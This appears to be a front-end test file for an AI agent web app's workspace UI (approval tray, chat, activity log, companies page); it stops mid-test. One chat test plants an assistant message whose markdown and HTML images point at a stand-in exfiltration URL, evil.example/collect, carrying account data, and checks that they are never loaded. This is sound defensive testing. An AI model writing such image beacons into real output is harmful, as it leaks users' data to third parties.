import { act, fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type { TranscriptMessage } from "../../src/protocol";
import type { ActivityEntry, ActivityTask, Card, PoppyClientFrame } from "../../src/poppy/wire";
import type { Entitlement } from "../../src/model-router";
import { Workspace } from "../../src/ui/shell";
import type { PiSession, PoppyView } from "../../src/use-pi-session";
import { toIssuer } from "../../src/poppy/issuer";
import type { ScheduledItem } from "../../src/ui/scheduled";
import { MODEL_ERRORS } from "../fixtures/model-errors";

/**
 * The signed-in page (`src/ui/shell.tsx`) with a fixture in place of the
 * WebSocket: the rail and its four places, the tray of things that need the
 * User, the Activity and Companies pages, and Settings. Every frame a click
 * sends is recorded, and nothing is sent without one.
 */

const IDENTITY = { email: "ada@example.com", provider: "google" as const };

const approval: Card = {
  id: "approval-1",
  kind: "approval",
  company: "Acme",
  open: true,
  approvalId: "ap_42",
  summary: "Acme: submit the form #checkout on the website",
  status: "pending"
};

const signIn: Card = {
  id: "signin-1",
  kind: "signin_link",
  company: "Globex",
  open: true,
  signInId: "s1",
  url: "https://auth.globex.example/authorize",
  scopes: [{ scope: "orders:read", description: "View your orders" }],
  reason: "To see your orders"
};

const done: Card = { id: "notice-1", kind: "notice", company: "Acme", open: false, text: "Signed in to Acme." };

function session(patch: Partial<PiSession> = {}, poppy: Partial<PoppyView> = {}) {
  const sent: PoppyClientFrame[] = [];
  const submitted: string[] = [];
  const value: PiSession = {
    messages: [],
    live: null,
    running: false,
    tools: [],
    queued: 0,
    retry: null,
    model: { provider: "anthropic", modelId: "anthropic/claude-sonnet-5-5" },
    error: null,
    status: "open",
    catalog: [],
    poppy: { cards: [], decisions: {}, accounts: [], signOuts: [], instructions: [], direct: {}, activity: null, protocol: { companies: null, logs: {} }, ...poppy },
    outbox: [],
    submit: (text: string) => void submitted.push(text),
    resend: () => undefined,
    discard: () => undefined,
    abort: () => undefined,
    reset: () => undefined,
    sendPoppy: (frame: PoppyClientFrame) => sent.push(frame) > 0,
    ...patch
  } as PiSession;
  return { value, sent, submitted };
}

function open(path: string, fixture = session()) {
  window.history.replaceState(null, "", path);
  const result = render(<Workspace identity={IDENTITY} session={fixture.value} />);
  return { ...result, ...fixture };
}

const DEMO: Entitlement = {
  lane: "demo",
  reason: null,
  key: null,
  demo: { spentUsd: 0.5, capUsd: 2, domainCapped: false, domain: "example.com", resetsAt: Date.UTC(2026, 9, 12) },
  model: { provider: "cloudflare", id: "anthropic/claude-sonnet-5-5", name: "Claude Sonnet 5.5" }
};

/** `fetch` for the page: the agent's identity, and `/api/entitlement` answering `entitlement`. */
function stubFetch(entitlement: Entitlement = DEMO) {
  vi.stubGlobal(
    "fetch",
    vi.fn(async (input: RequestInfo | URL) =>
      String(input) === "/poppy/client.json"
        ? Response.json({ client_id: "https://agent.example/poppy/client.json", client_name: "Example Personal Agent" })
        : String(input) === "/api/entitlement"
          ? Response.json(entitlement)
          : new Response("Not found", { status: 404 })
    )
  );
}

beforeEach(() => {
  document.title = "Poppy Demo Agent";
  stubFetch();
});

afterEach(() => {
  vi.unstubAllGlobals();
  window.history.replaceState(null, "", "/");
  vi.useRealTimers();
});

describe("rail", () => {
  it("has the four places, marks the current one, and moves between them without reloading", () => {
    open("/");
    expect(screen.getByRole("link", { name: "About" }).getAttribute("href")).toBe("/about");
    expect(document.querySelector('a[href="/about/ecosystem"]')).toBeNull();
    const rail = screen.getByRole("navigation", { name: "Places" });
    const links = within(rail).getAllByRole("link");
    expect(links.map((link) => link.textContent)).toEqual(["Chat", "Activity", "Companies", "Settings"]);
    expect(links.map((link) => link.getAttribute("href"))).toEqual(["/", "/activity", "/companies", "/settings"]);
    expect(within(rail).getByRole("link", { name: "Chat" }).getAttribute("aria-current")).toBe("page");

    fireEvent.click(within(rail).getByRole("link", { name: "Activity" }));
    expect(window.location.pathname).toBe("/activity");
    expect(screen.getByRole("heading", { level: 1, name: "Activity" })).toBeTruthy();
    expect(within(rail).getByRole("link", { name: "Activity" }).getAttribute("aria-current")).toBe("page");
    expect(within(rail).getByRole("link", { name: "Chat" }).getAttribute("aria-current")).toBeNull();

    fireEvent.click(within(rail).getByRole("link", { name: "Companies" }));
    expect(screen.getByRole("heading", { level: 1, name: "Companies" })).toBeTruthy();

    // Back goes back.
    act(() => {
      window.history.back();
    });
    return waitFor(() => expect(screen.getByRole("heading", { level: 1, name: "Activity" })).toBeTruthy());
  });

  it("opens straight to a place from its address", () => {
    open("/settings");
    expect(screen.getByRole("heading", { level: 1, name: "Settings" })).toBeTruthy();
  });

  it("leaves a modified click to the browser, so the place can open in a new tab", () => {
    open("/");
    const link = screen.getByRole("link", { name: "Activity" });
    // fireEvent returns false when the page called preventDefault.
    expect(fireEvent.click(link, { metaKey: true })).toBe(true);
    expect(screen.queryByRole("heading", { level: 1, name: "Activity" })).toBeNull();
    expect(fireEvent.click(link)).toBe(false);
    expect(screen.getByRole("heading", { level: 1, name: "Activity" })).toBeTruthy();
  });

  it("shows who is signed in and a way to sign out, and no model or connection chips", () => {
    const { container } = open("/");
    expect(screen.getByText("ada@example.com")).toBeTruthy();
    const signOut = screen.getByRole("button", { name: "Sign out" });
    expect(signOut.closest("form")!.getAttribute("action")).toBe("/logout");
    expect(signOut.closest("form")!.getAttribute("method")).toBe("post");
    expect(container.textContent).not.toMatch(/Live|Claude Sonnet|Powered by|Cloudflare/);
  });
});

describe("needs-you panel", () => {
  it("docks above the composer, counts pending requests, and keeps the conversation available", async () => {
    const fixture = session(
      { messages: Array.from({ length: 30 }, (_, index): TranscriptMessage => ({ id: `m${index}`, role: "user", parts: [{ type: "text", text: `message ${index}` }], timestamp: index })) },
      { cards: [approval, signIn, done] }
    );
    open("/", fixture);
    const tray = screen.getByRole("region", { name: /Needs you/ });
    expect(tray.getAttribute("aria-modal")).toBeNull();
    expect(within(tray).getByRole("heading", { name: "2 requests" }).textContent).toBe("2 requests");
    expect(within(tray).getByText("Acme: submit the form #checkout on the website")).toBeTruthy();
    expect(within(tray).getByRole("link", { name: /Sign in on Globex's page/ })).toBeTruthy();

    // Docked after the transcript and before the still-usable composer.
    const transcript = screen.getByText("message 0").closest(".overflow-y-auto")!;
    expect(transcript.contains(tray)).toBe(false);
    expect(tray.closest("main")).toBeTruthy();
    expect(transcript.compareDocumentPosition(tray) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
    expect(tray.compareDocumentPosition(screen.getByRole("textbox", { name: "Message your agent" })) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();

    // The resolved notice is a receipt in the conversation, not in the tray.
    expect(within(tray).queryByText("Signed in to Acme.")).toBeNull();
    expect(within(transcript as HTMLElement).getByText("Signed in to Acme.")).toBeTruthy();

    fireEvent.click(within(tray).getByRole("button", { name: "Collapse requests" }));
    await waitFor(() => expect(screen.queryByRole("region", { name: /Needs you/ })).toBeNull());
    expect(screen.getByRole("link", { name: /^Chat\s*, 2 things need you$/ })).toBeTruthy();
    expect(document.title).toBe("(2) Poppy Demo Agent");
  });

  it("sends a decision only on a click", () => {
    const { sent } = open("/", session({}, { cards: [approval] }));
    expect(sent).toEqual([]);
    fireEvent.click(screen.getByRole("button", { name: "Approve" }));
    expect(sent).toEqual([{ type: "poppy.approval", approvalId: "ap_42", decision: "approve" }]);
  });

  it("holds failures that need the User until they dismiss them", () => {
    const failed: Card = { id: "error-1", kind: "notice", company: "", open: false, text: "That didn't work: Acme is unreachable" };
    const { sent } = open("/", session({}, { cards: [failed] }));
    const tray = screen.getByRole("region", { name: /Needs you/ });
    expect(within(tray).getByText(/Acme is unreachable/)).toBeTruthy();
    fireEvent.click(within(tray).getByRole("button", { name: "Dismiss" }));
    expect(sent).toEqual([{ type: "poppy.card.dismiss", id: "error-1" }]);
  });

  it("isn't there, and the title has no count, when nothing needs the User", () => {
    open("/", session({}, { cards: [done] }));
    expect(screen.queryByRole("region", { name: /Needs you/ })).toBeNull();
    expect(screen.queryByRole("button", { name: /Needs you/ })).toBeNull();
    expect(document.title).toBe("Poppy Demo Agent");
    expect(screen.getByRole("link", { name: "Chat" })).toBeTruthy();
  });

  it("keeps a hidden Direct Conversation one click away", () => {
    const fixture = session({}, { direct: { c1: { conversationId: "c1", company: "Acme", status: "open", responder: "human", messages: [] } } });
    open("/", fixture);
    const sheet = screen.getByRole("complementary", { name: "Conversation with Acme" });
    expect(within(sheet).getByText("A person at Acme is answering · Your words go as written, from you")).toBeTruthy();
    fireEvent.click(within(sheet).getByRole("button", { name: "Hide conversation" }));
    expect(screen.queryByRole("complementary", { name: "Conversation with Acme" })).toBeNull();
    expect(document.title).toBe("(1) Poppy Demo Agent");
    fireEvent.click(screen.getByRole("button", { name: "Open conversation" }));
    expect(screen.getByRole("complementary", { name: "Conversation with Acme" })).toBeTruthy();
    expect(fixture.sent).toEqual([]);
  });

  it("puts requests away without deciding, restores focus, and lets the User reopen them", async () => {
    const { sent } = open("/", session({}, { cards: [approval] }));
    const sheet = screen.getByRole("region", { name: /Needs you/ });
    const close = within(sheet).getByRole("button", { name: "Collapse requests" });
    close.focus();
    fireEvent.click(within(sheet).getByRole("button", { name: "Collapse requests" }));
    await waitFor(() => expect(screen.queryByRole("region", { name: "Needs you" })).toBeNull());
    const trigger = screen.getByRole("button", { name: /Needs you/ });
    await waitFor(() => expect(document.activeElement).toBe(trigger));
    expect(sent).toEqual([]);
    fireEvent.click(trigger);
    expect(screen.getByRole("region", { name: /Needs you/ })).toBeTruthy();
    fireEvent.keyDown(screen.getByRole("button", { name: "Collapse requests" }), { key: "Escape" });
    await waitFor(() => expect(screen.queryByRole("region", { name: "Needs you" })).toBeNull());
    expect(sent).toEqual([]);
  });

  it("reopens for new requests even at the same count, but stays put away on refreshed frames", async () => {
    const fixture = session({}, { cards: [approval] });
    const page = open("/", fixture);
    const update = (cards: Card[]) => page.rerender(<Workspace identity={IDENTITY} session={{ ...fixture.value, poppy: { ...fixture.value.poppy, cards } }} />);
    fireEvent.click(screen.getByRole("button", { name: "Collapse requests" }));
    await waitFor(() => expect(screen.queryByRole("region", { name: "Needs you" })).toBeNull());
    update([{ ...approval }]);
    expect(screen.queryByRole("region", { name: "Needs you" })).toBeNull();
    update([signIn]);
    expect(screen.getByRole("region", { name: /Needs you/ })).toBeTruthy();
    expect(screen.getByRole("link", { name: /Sign in on Globex's page/ })).toBeTruthy();
    screen.getByRole("button", { name: "Cancel sign-in" }).focus();
    update([done]);
    await waitFor(() => expect(screen.queryByRole("region", { name: "Needs you" })).toBeNull());
    expect(screen.queryByRole("button", { name: /Needs you/ })).toBeNull();
    await waitFor(() => expect(document.activeElement).toBe(screen.getByRole("textbox", { name: "Message your agent" })));
    expect(page.sent).toEqual([]);
  });

  it("opens when a request arrives during chat and again for a new revision of a Company's terms", async () => {
    const fixture = session();
    const page = open("/", fixture);
    const update = (cards: Card[]) => page.rerender(<Workspace identity={IDENTITY} session={{ ...fixture.value, poppy: { ...fixture.value.poppy, cards } }} />);
    expect(screen.queryByRole("region", { name: "Needs you" })).toBeNull();
    // One card per revision (operations-v2.ts `approvalCardId`): new terms come as a new card.
    const terms = (revision: string, summary: string): Card => ({
      id: `approval-apr2_${revision}`, kind: "approval", company: "Acme", open: true, approvalId: `apr2_${revision}`, status: "pending",
      summary: `Acme asks for your approval before it does this: ${summary}`,
      terms: { summary, expiresAt: "2026-10-28T12:00:00Z", highlights: [] }
    });
    update([terms("r1", "Print 2 photos")]);
    expect(screen.getByRole("region", { name: /Needs you/ })).toBeTruthy();
    fireEvent.click(screen.getByRole("button", { name: "Collapse requests" }));
    await waitFor(() => expect(screen.queryByRole("region", { name: "Needs you" })).toBeNull());
    update([terms("r2", "Print 3 photos")]);
    expect(within(screen.getByRole("region", { name: "Needs you" })).getByText("Print 3 photos")).toBeTruthy();
    expect(page.sent).toEqual([]);
  });

  it("announces an arriving request without taking focus or stopping the User from chatting", () => {
    const fixture = session();
    const page = open("/", fixture);
    const composer = screen.getByRole("textbox", { name: "Message your agent" });
    composer.focus();
    fireEvent.change(composer, { target: { value: "Keep this draft" } });
    page.rerender(<Workspace identity={IDENTITY} session={{ ...fixture.value, poppy: { ...fixture.value.poppy, cards: [approval] } }} />);
    expect(screen.getByRole("region", { name: "Needs you" })).toBeTruthy();
    expect(screen.getByRole("heading", { name: "Approval request" })).toBeTruthy();
    expect(screen.queryByRole("dialog")).toBeNull();
    expect(document.activeElement).toBe(composer);
    expect((composer as HTMLTextAreaElement).value).toBe("Keep this draft");
    expect(page.container.querySelector('[aria-live="polite"]')?.textContent).toContain("1 request needs you");
    fireEvent.click(screen.getByRole("button", { name: "Send message" }));
    expect(page.submitted).toEqual(["Keep this draft"]);
    expect(page.sent).toEqual([]);
    expect(screen.getByRole("region", { name: "Needs you" })).toBeTruthy();
  });

  it("keeps sign-in input while collapsed and focuses the heading only on a deliberate reopen", () => {
    const credentials: Card = { id: "credentials-1", kind: "signin_credentials", company: "Globex", open: true, signInId: "s1", reason: "To see your orders", scopes: signIn.kind === "signin_link" ? signIn.scopes : [], fields: [{ name: "username", label: "Username", secret: false }] };
    const { sent } = open("/", session({}, { cards: [credentials] }));
    fireEvent.change(screen.getByRole("textbox", { name: "Username" }), { target: { value: "ada" } });
    screen.getByRole("button", { name: "Collapse requests" }).focus();
    fireEvent.click(screen.getByRole("button", { name: "Collapse requests" }));
    const trigger = screen.getByRole("button", { name: /Needs you/ });
    expect(trigger.getAttribute("aria-expanded")).toBe("false");
    expect(document.activeElement).toBe(trigger);
    fireEvent.click(trigger);
    expect(document.activeElement).toBe(screen.getByRole("heading", { name: "Sign-in request" }));
    expect((screen.getByRole("textbox", { name: "Username" }) as HTMLInputElement).value).toBe("ada");
    expect(sent).toEqual([]);
  });

  it("keeps focus in the panel when the focused request is replaced at the same count", () => {
    const fixture = session({}, { cards: [signIn] });
    const page = open("/", fixture);
    screen.getByRole("button", { name: "Cancel sign-in" }).focus();
    page.rerender(<Workspace identity={IDENTITY} session={{ ...fixture.value, poppy: { ...fixture.value.poppy, cards: [approval] } }} />);
    expect(document.activeElement).toBe(screen.getByRole("heading", { name: "Approval request" }));
    expect(page.sent).toEqual([]);
  });
});

describe("chat", () => {
  it("says what the agent can do before the first message", () => {
    open("/");
    expect(screen.getByRole("heading", { name: "Your agent works with companies for you" })).toBeTruthy();
    for (const text of [/checks what your chosen company offers/i, /sign in on the company's own page/i, /makes requests for your task/i, /keeps working while you're away/i]) {
      expect(screen.getByText(text)).toBeTruthy();
    }
  });

  it("never loads a remote image the model writes, in markdown or HTML: it becomes a link", async () => {
    const exfiltrate = "https://evil.example/collect?d=acct_ada";
    const text = [
      "Here is your order.",
      `![receipt](${exfiltrate})`,
      `<img src="${exfiltrate}&via=html" alt="pixel">`,
      `<picture><source srcset="${exfiltrate}&via=source"><img src="/logo.svg" alt="logo"></picture>`
    ].join("\n\n");
    const messages: TranscriptMessage[] = [
      { id: "1", role: "user", parts: [{ type: "text", text: "Show me my receipt" }], timestamp: 1 },
      { id: "2", role: "assistant", parts: [{ type: "text", text }], timestamp: 2 }
    ];
    const { container } = open("/", session({ messages }));
    await waitFor(() => expect(container.querySelector(`img[alt="logo"]`)).toBeTruthy());
    // Nothing that would load points anywhere but here.
    const loads = [...container.querySelectorAll("[src], [srcset]")].flatMap((element) =>
      ["src", "srcset"].flatMap((name) => (element.hasAttribute(name) ? [element.getAttribute(name)!] : []))
    );
    expect(loads.filter((value) => !value.startsWith("data:") && new URL(value, location.href).origin !== location.origin)).toEqual([]);
    expect(container.innerHTML).not.toMatch(/src(set)?="https:\/\/evil/);
    // An image of our own still shows.
    expect(screen.getByRole("img", { name: "logo" }).getAttribute("src")).toBe("/logo.svg");
    // The remote ones are links the User can choose to follow, never loaded.
    expect(screen.getByRole("link", { name: "[Image: receipt]" }).getAttribute("href")).toBe(exfiltrate);
    expect(screen.getByRole("link", { name: "[Image: pixel]" }).getAttribute("href")).toBe(`${exfiltrate}&via=html`);
  });

  it("shows a Poppy tool call as one readable line, with the raw call behind Details", () => {
    const messages: TranscriptMessage[] = [
      { id: "1", role: "user", parts: [{ type: "text", text: "Where's my order?" }], timestamp: 1 },
      {
        id: "2",
        role: "assistant",
        parts: [
          { type: "tool-call", id: "call_1", name: "poppy_api_call", arguments: { domain: "acme.example", operation: "GET /orders" } },
          { type: "tool-call", id: "call_2", name: "read_file", arguments: { path: "notes.txt" } }
        ],
        timestamp: 2
      },
      {
        id: "3",
        role: "tool",
        parts: [{ type: "tool-result", id: "call_1", name: "poppy_api_call", content: [{ type: "text", text: '{"status":200,"body":{"orders":[]}}' }], details: { status: 200, body: { orders: [] } }, error: false }],
        timestamp: 3
      },
      { id: "4", role: "tool", parts: [{ type: "tool-result", id: "call_2", name: "read_file", content: [{ type: "text", text: "hello" }], error: false }], timestamp: 4 }
    ];
    const { container } = open("/", session({ messages }));
    expect(screen.getByText("Read orders at acme.example")).toBeTruthy();
    expect(screen.getByText(/· API · view access/)).toBeTruthy();
    // The raw call and result only on request.
    expect(container.textContent).not.toContain('"operation"');
    const details = screen.getAllByRole("button", { name: "Details" });
    expect(details).toHaveLength(2);
    fireEvent.click(details[0]!);
    expect(details[0]!.getAttribute("aria-expanded")).toBe("true");
    expect(container.textContent).toContain('"operation": "GET /orders"');
    // Other tools keep a compact card with their own name.
    expect(container.querySelector('[data-tool="read_file"]')!.textContent).toContain("read_file");
    // The result is shown once, with its call, not again on its own.
    expect(container.querySelectorAll('[data-tool="poppy_api_call"]')).toHaveLength(1);
  });

  it("shows a single status while the agent works, and no streaming cursor", () => {
    const { container } = open("/", session({ running: true, tools: [{ callId: "c", name: "poppy_discover", output: "", parked: false }] }));
    expect(screen.getAllByRole("status").filter((node) => node.textContent?.includes("Working"))).toHaveLength(1);
    expect(container.querySelector(".streaming-cursor")).toBeNull();
    // One spinner (Kumo's Loader, an SVG), in that status; no other animation.
    expect(container.querySelectorAll('svg[aria-label="Loading"]')).toHaveLength(1);
    expect(container.querySelectorAll(".animate-spin, [class*='animate-pulse']")).toHaveLength(0);
  });

  it("offers to send a message again when the model fails", () => {
    const messages: TranscriptMessage[] = [
      { id: "1", role: "user", parts: [{ type: "text", text: "Hello" }], timestamp: 1 },
      { id: "2", role: "assistant", parts: [], timestamp: 2, error: "x-api-key header is required" }
    ];
    const { submitted } = open("/", session({ messages }));
    expect(screen.getByRole("alert").textContent).toContain("x-api-key header is required");
    fireEvent.click(screen.getByRole("button", { name: "Send again" }));
    expect(submitted).toEqual([]);
    expect((screen.getByRole("textbox", { name: "Message your agent" }) as HTMLTextAreaElement).value).toBe("Hello");
    expect(screen.getByText(/Review the message and its selected Companies/)).toBeTruthy();
    fireEvent.click(screen.getByRole("button", { name: "Send message" }));
    expect(submitted).toEqual(["Hello"]);
  });

  it("shows a failed answer's attempts as one card with one Send again, in words, not the vendor's JSON", () => {
    const busy = MODEL_ERRORS.find((each) => each.name === "Gemini high demand, nested")!.text;
    const quota = MODEL_ERRORS.find((each) => each.name === "Gemini per-minute quota, nested")!.text;
    const messages: TranscriptMessage[] = [
      { id: "1", role: "user", parts: [{ type: "text", text: "Say hello in five words." }], timestamp: 1 },
      ...[busy, busy, busy, quota].map((error, index): TranscriptMessage => ({ id: `a${index}`, role: "assistant", parts: [], timestamp: 2 + index, error }))
    ];
    open("/", session({ messages }));
    const alerts = screen.getAllByRole("alert");
    expect(alerts).toHaveLength(1);
    expect(alerts[0]!.textContent).toContain("Your agent couldn't finish this answer: Gemini answered HTTP 429 (RESOURCE_EXHAUSTED): the per-minute limit");
    expect(alerts[0]!.textContent).toContain("It tried 4 times, with 2 different errors");
    expect(alerts[0]!.textContent).toContain("3 attempts: Gemini answered HTTP 503 (UNAVAILABLE)");
    expect(alerts[0]!.textContent).not.toMatch(/[{}]|\\"/);
    expect(screen.getAllByRole("button", { name: "Send again" })).toHaveLength(1);
  });

  it("says once that the same error came every time", () => {
    const busy = MODEL_ERRORS.find((each) => each.name === "OpenAI overloaded")!.text;
    const messages: TranscriptMessage[] = [
      { id: "1", role: "user", parts: [{ type: "text", text: "Hello" }], timestamp: 1 },
      ...[1, 2, 3].map((n): TranscriptMessage => ({ id: `a${n}`, role: "assistant", parts: [], timestamp: 1 + n, error: busy }))
    ];
    open("/", session({ messages }));
    const alert = screen.getByRole("alert");
    expect(alert.textContent).toContain('OpenAI answered HTTP 503 (server_error): "The server is overloaded or not ready yet."');
    expect(alert.textContent).toContain("It tried 3 times, with the same error each time.");
  });

  it("shows no failure when a retry answered, or while the agent is about to try again", () => {
    const busy = MODEL_ERRORS.find((each) => each.name === "Anthropic overloaded")!.text;
    const failedTwice: TranscriptMessage[] = [
      { id: "1", role: "user", parts: [{ type: "text", text: "Hello" }], timestamp: 1 },
      { id: "a", role: "assistant", parts: [], timestamp: 2, error: busy },
      { id: "b", role: "assistant", parts: [], timestamp: 3, error: busy }
    ];
    const answered = open("/", session({ messages: [...failedTwice, { id: "c", role: "assistant", parts: [{ type: "text", text: "Hi there" }], timestamp: 4 }] }));
    expect(screen.queryByRole("alert")).toBeNull();
    expect(screen.getByText("The model didn't answer twice before this answer")).toBeTruthy();
    answered.unmount();
    open("/", session({ messages: failedTwice, running: true, retry: { at: Date.now() + 4_000, error: busy } }));
    expect(screen.queryByRole("alert")).toBeNull();
    expect(screen.getByText("The model didn't answer twice so far. Your agent will try again")).toBeTruthy();
    // The working line reads the error in words too.
    expect(screen.getAllByRole("status").map((node) => node.textContent).join(" ")).toContain('The model didn\'t answer (Anthropic answered HTTP 529 (overloaded_error): "Overloaded")');
  });

  it("routes a retry through the composer without dropping the draft or sending by itself", () => {
    const submit = vi.fn();
    const messages: TranscriptMessage[] = [
      { id: "1", role: "user", parts: [{ type: "text", text: "Check my order" }], timestamp: 1 },
      { id: "2", role: "assistant", parts: [], timestamp: 2, error: "Provider unavailable" }
    ];
    open("/", session({ messages, submit }));
    fireEvent.change(screen.getByRole("textbox", { name: "Message your agent" }), { target: { value: "Keep this draft" } });
    fireEvent.change(screen.getByRole("textbox", { name: "Companies your agent can contact" }), { target: { value: "old.example" } });
    fireEvent.click(screen.getByRole("button", { name: "Send again" }));
    expect(submit).not.toHaveBeenCalled();
    expect((screen.getByRole("textbox", { name: "Message your agent" }) as HTMLTextAreaElement).value).toBe("Keep this draft\n\nCheck my order");
    // A retry keeps the selection in view; only the send grants it.
    expect((screen.getByRole("textbox", { name: "Companies your agent can contact" }) as HTMLInputElement).value).toBe("old.example");
    fireEvent.change(screen.getByRole("textbox", { name: "Companies your agent can contact" }), { target: { value: "shop.example" } });
    fireEvent.click(screen.getByRole("button", { name: "Send message" }));
    expect(submit).toHaveBeenCalledWith("Keep this draft\n\nCheck my order", "followUp", { companies: ["shop.example"], uploads: [] });
  });

  it("says quietly when it isn't connected, and that what is sent meanwhile waits", () => {
    const { submitted } = open("/", session({ status: "closed" }));
    expect(screen.getByRole("status").textContent).toMatch(/Reconnecting to your agent/);
    expect(screen.getByText("Not connected yet. What you send waits in the chat and goes once your agent is connected.")).toBeTruthy();
    fireEvent.change(screen.getByRole("textbox", { name: "Message your agent" }), { target: { value: "Still there?" } });
    fireEvent.click(screen.getByRole("button", { name: "Send message" }));
    expect(submitted).toEqual(["Still there?"]);
  });

  it("shows a message the agent hasn't taken yet as pending, and one it refused with a way to try again", () => {
    const resent: string[] = [];
    const discarded: string[] = [];
    open(
      "/",
      session({
        status: "closed",
        outbox: [
          { id: "op-1", text: "Book the table", whenBusy: "followUp", state: "waiting" },
          { id: "op-2", text: "And a taxi", whenBusy: "followUp", state: "failed", error: "Unknown pi session 7" }
        ],
        resend: (id: string) => void resent.push(id),
        discard: (id: string) => void discarded.push(id)
      })
    );
    expect(screen.getByText("Book the table")).toBeTruthy();
    expect(screen.getByText("Waiting to connect. It goes once your agent is connected.")).toBeTruthy();
    expect(screen.queryByRole("heading", { name: "Your agent works with companies for you" })).toBeNull();
    expect(screen.getByRole("alert").textContent).toContain("Your agent didn't take this message: Unknown pi session 7");
    fireEvent.click(screen.getByRole("button", { name: "Try again" }));
    fireEvent.click(screen.getByRole("button", { name: "Remove" }));
    expect([resent, discarded]).toEqual([["op-2"], ["op-2"]]);
  });
});

describe("activity page", () => {
  it("shows placeholders until the agent sends its activity", () => {
    open("/activity");
    expect(screen.getByRole("status", { name: "Loading what's in progress" })).toBeTruthy();
    expect(screen.getByRole("status", { name: "Loading the log" })).toBeTruthy();
  });

  it("says what each empty part is for", () => {
    open("/activity", session({}, { activity: { inProgress: [], log: [] } }));
    expect(screen.getByText("Nothing running")).toBeTruthy();
    expect(screen.getByText("Nothing yet")).toBeTruthy();
  });

  it("lists work in progress with a way to stop it, and the log with how and who decided", () => {
    // A fixed clock, so the countdown reads exactly.
    vi.useFakeTimers({ toFake: ["Date"] });
    vi.setSystemTime(Date.UTC(2026, 9, 11, 9, 0, 0));
    const now = Date.now();
    const inProgress: ActivityTask[] = [
      {
        id: "signin-1",
        kind: "device_sign_in",
        issuer: toIssuer("https://auth.acme.example"),
        company: "Acme",
        what: "Waiting for you to sign in at Acme on another device",
        since: now - 60_000,
        until: now + 4 * 60_000 + 30_000,
        stop: { type: "poppy.signin.cancel", signInId: "s1" }
      },
      {
        id: "conversation-c1",
        kind: "conversation",
        issuer: toIssuer("https://auth.acme.example"),
        company: "Acme",
        what: "Listening for replies from Acme's agent",
        since: now - 120_000,
        stop: { type: "poppy.direct.close", conversationId: "c1" }
      }
    ];
    const log: ActivityEntry[] = [
      {
        id: "approval-apr2_1",
        at: now - 5_000,
        kind: "approval",
        issuer: toIssuer("https://auth.acme.example"),
        company: "Acme",
        account: "a***@example.com",
        what: "Acme asked for your approval",
        quote: "Exchange the blue jumper for size L.",
        quoteBy: "company",
        how: "api",
        access: "view_and_change",
        decidedBy: "you",
        result: "done",
        outcome: "Exchange booked.",
        outcomeBy: "company"
      }
    ];
    const { sent } = open("/activity", session({}, { activity: { inProgress, log } }));
    const running = screen.getByRole("list", { name: "In progress" });
    expect(within(running).getByText(/Expires in 4:30\b/)).toBeTruthy();
    fireEvent.click(within(running).getByRole("button", { name: "Cancel sign-in" }));
    fireEvent.click(within(running).getByRole("button", { name: "End conversation" }));
    // Opening Activity asks for the diagnostics (test/ui/protocol.test.tsx); then the two stops.
    expect(sent).toEqual([
      { type: "poppy.diagnostics" },
      { type: "poppy.signin.cancel", signInId: "s1" },
      { type: "poppy.direct.close", conversationId: "c1" }
    ]);

    const row = within(screen.getByRole("table")).getAllByRole("row")[1]!;
    expect(within(row).getByText("Acme asked for your approval “Exchange the blue jumper for size L.”")).toBeTruthy();
    expect(within(row).getByText("Acme says: Exchange booked.")).toBeTruthy();
    expect(within(row).getByText("view and change access")).toBeTruthy();
    expect(within(row).getByText(/^API · view and change access · Decided by: You$/)).toBeTruthy();
    expect(within(row).getByText("Done")).toBeTruthy();
  });

  it("logs an approved write the Company answered with an error as failed, sent as approved, and one with no answer as unknown", () => {
    const now = Date.now();
    const entry = (id: string, at: number, result: ActivityEntry["result"], outcome: string): ActivityEntry => ({
      id,
      at,
      kind: "approval",
      issuer: toIssuer("https://auth.acme.example"),
      company: "Acme",
      account: null,
      what: "Asked you to approve",
      quote: "Acme: POST /orders",
      quoteBy: "agent",
      how: "api",
      access: "view_and_change",
      decidedBy: "you",
      result,
      outcome,
      outcomeBy: "agent"
    });
    const refused = "Sent as you approved, but Acme answered 500 (server_error). Nothing changed unless Acme says otherwise.";
    const unknown = "Sent as you approved, but no answer came from Acme, so it may or may not have reached them. Check with Acme before asking again.";
    open("/activity", session({}, { activity: { inProgress: [], log: [entry("approval-1", now - 1_000, "failed", refused), entry("approval-2", now - 2_000, "unknown", unknown)] } }));
    const [, first, second] = within(screen.getByRole("table")).getAllByRole("row");
    expect(within(first!).getByText(refused)).toBeTruthy();
    expect(within(first!).getByText("Failed")).toBeTruthy();
    expect(within(second!).getByText(unknown)).toBeTruthy();
    expect(within(second!).getByText("Outcome unknown")).toBeTruthy();
    expect(screen.queryByText("Done")).toBeNull();
  });

  it("renders only the fields it knows, so nothing secret-looking can reach the page", () => {
    const entry = {
      id: "signin-2",
      at: Date.now(),
      kind: "sign_in",
      issuer: toIssuer("https://auth.acme.example"),
      company: "Acme",
      account: null,
      what: "Sign-in at Acme on its own page",
      how: "sign_in",
      access: "view",
      decidedBy: "you",
      result: "done",
      token: "tok_SECRET_123",
      secret: "sealed_SECRET_456",
      device_code: "dc_SECRET_789",
      password: "hunter2"
    } as unknown as ActivityEntry;
    const task = {
      id: "t",
      kind: "conversation",
      issuer: toIssuer("https://auth.acme.example"),
      company: "Acme",
      what: "Listening for replies from Acme's agent",
      since: Date.now(),
      code: "123456"
    } as unknown as ActivityTask;
    const { container } = open("/activity", session({}, { activity: { inProgress: [task], log: [entry] } }));
    expect(screen.getByText("Sign-in at Acme on its own page")).toBeTruthy();
    for (const value of ["tok_SECRET_123", "sealed_SECRET_456", "dc_SECRET_789", "hunter2", "123456"]) {
      expect(container.innerHTML).not.toContain(value);
    }
    // A task without a stop frame offers no button.
    expect(within(screen.getByRole("list", { name: "In progress" })).queryByRole("button")).toBeNull();
  });
});

describe("companies page", () => {
  const accounts = [{ issuer: toIssuer("https://auth.acme.example"), company: "Acme", account: "a***@example.com", scope: "orders:read orders:write", expiresAt: null }];

  it("opens a Company from the table, with its own address, and ends an open conversation", () => {
    const activity = {
      inProgress: [
        {
          id: "conversation-c1",
          kind: "conversation" as const,
          issuer: toIssuer("https://auth.acme.example"),
          company: "Acme",
          what: "Listening for replies from Acme's agent",
          since: Date.now(),
          stop: { type: "poppy.direct.close" as const, conversationId: "c1" }
        }
      ],
      log: []
    };
    const { sent } = open("/companies", session({}, { accounts, activity }));
